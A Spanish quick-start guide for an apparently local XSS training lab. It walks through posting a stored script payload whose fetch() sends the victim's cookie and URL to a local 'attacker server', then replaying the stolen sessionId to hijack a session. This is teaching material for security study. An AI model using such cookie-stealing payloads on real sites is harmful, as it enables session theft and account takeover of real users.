# 🚀 Guía de Inicio Rápido

## Iniciar el Laboratorio

```bash
./start-lab.sh
```

Esto iniciará automáticamente:
- ✅ Aplicación vulnerable en `http://localhost:3000`
- ✅ Servidor atacante en `http://localhost:4000`

## Detener el Laboratorio

```bash
./stop-lab.sh
```

O presiona `Ctrl+C` en la terminal donde ejecutaste `start-lab.sh`

## 🎯 Primera Explotación (5 minutos)

### 1. Inicia Sesión
- Ve a `http://localhost:3000`
- Usuario: `admin` / Contraseña: `admin123`

### 2. Abre el Panel del Atacante
- En otra pestaña: `http://localhost:4000/panel.html`
- Activa "Auto-refresh"

### 3. Inyecta XSS
- En la app vulnerable, ve a "Comentarios"
- Pega este payload:
  ```html
  <script>fetch('http://localhost:4000/steal',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({cookie:document.cookie,url:window.location.href})})</script>
  ```
- Haz click en "Publicar Comentario"

### 4. Verifica el Robo
- Ve al panel del atacante
- ¡Verás tu cookie robada! 🎉

### 5. Secuestra la Sesión
- Copia la `sessionId` del panel
- Abre el navegador en modo incógnito
- Ve a `http://localhost:3000`
- Inicia sesión con cualquier usuario
- Ve a "Session Hijacking"
- Pega la sessionId robada
- ¡Sesión secuestrada! 🔓

## 📚 Próximos Pasos

1. Lee el [README.md](README.md) completo
2. Sigue la [Guía de Burp Suite](docs/BURP_SUITE_GUIDE.md)
3. Prueba todos los [Payloads](docs/PAYLOADS.md)
4. Experimenta con diferentes vectores de ataque

## 🛡️ URLs Útiles

**Aplicación Vulnerable:**
- Login: `http://localhost:3000`

**Servidor Atacante:**
- Panel: `http://localhost:4000/panel.html`
- Instrucciones: `http://localhost:4000/instructions.html`
- Página maliciosa: `http://localhost:4000/malicious.html`

## ⚡ Troubleshooting

### Puerto en uso
```bash
# Mata procesos en los puertos
lsof -ti:3000 | xargs kill -9
lsof -ti:4000 | xargs kill -9
```

### Reinstalar dependencias
```bash
cd vulnerable-app && rm -rf node_modules && npm install
cd ../attacker-server && rm -rf node_modules && npm install
```

---

**¡Feliz Hacking (Ético)! 🎭**
